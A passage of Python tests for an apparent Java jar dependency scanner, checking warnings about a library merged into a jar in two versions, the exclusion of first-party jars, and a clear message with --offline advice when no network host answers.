    told = [text for text in result["warnings"] if "more than one version" in text]
    assert len(told) == 1 and "1 library was merged into a jar in more than one version (org.example:json 2.11 beside 2.9; in " in told[0]
    # One that lies in the jar as an agent has its own (inst/) is told of as well.
    hidden = [(f"inst/{name}", text) for name, text in (pom_properties("json", "2.9"), pom_properties("json", "2.11"))]
    (tmp_path / "app-1.0.jar").write_bytes(merged_jar(pom_properties("app", "1.0"), *hidden))
    result = scan([tmp_path], Net(tmp_path / "cache", transport=ScriptedTransport({})), Options())
    assert [(entry["version"], entry["other_versions"]) for entry in result["merged_in_two_versions"]] == [("2.11", ["2.9"])]
    # An own jar is not in the result, and what is merged into it is.
    (tmp_path / "app-1.0.jar").write_bytes(merged_jar(pom_properties("app", "0.9"), pom_properties("app", "1.0"),
                                                      pom_properties("json", "2.9"), pom_properties("json", "2.11")))
    result = scan([tmp_path], Net(tmp_path / "cache", transport=ScriptedTransport({})), Options(first_party_jars=("app-",)))
    assert [item["name"] for item in result["components"]] == ["org.example:json"]
    assert [entry["package"] for entry in result["merged_in_two_versions"]] == ["org.example:json"]
    # Two jars with a version each are no such case.
    (tmp_path / "app-1.0.jar").write_bytes(make_jar("org.example", "json", "2.9"))
    (tmp_path / "json-2.11.jar").write_bytes(make_jar("org.example", "json", "2.11"))
    result = scan([tmp_path], Net(tmp_path / "cache", transport=ScriptedTransport({})), Options())
    assert result["merged_in_two_versions"] == [] and not any("more than one version" in text for text in result["warnings"])


def test_a_scan_without_a_network_says_so_at_once(tmp_path):
    """Ten minutes of retries went by without a word."""
    def nowhere(*_):
        raise ConnectionRefusedError(111, "Connection refused")
    (tmp_path / "lib-1.0.jar").write_bytes(make_jar("org.example", "lib", "1.0"))
    for offline, expected in ((False, 1), (True, 0), (False, 1)):
        said = []
        net = Net(cache_dir=tmp_path / "cache", transport=nowhere, sleep=lambda s: None, offline=offline)
        scan([tmp_path / "lib-1.0.jar"], net, Options(), log=said.append)
        told = [line for line in said if line.startswith("cannot connect to ")]
        assert len(told) == expected
        assert not told or "(Connection refused)" in told[0]
        # What to do about it is said when it is clear that nobody answers, not at the first host that does not.
        advice = [line for line in said if "--offline" in line]
        assert len(advice) == expected and not any("--offline" in line for line in told)
        # The scan is over: there is nothing to stop.
        assert not advice or advice[0].startswith("none of the hosts asked has answered; without a network, scan with --offline: ")
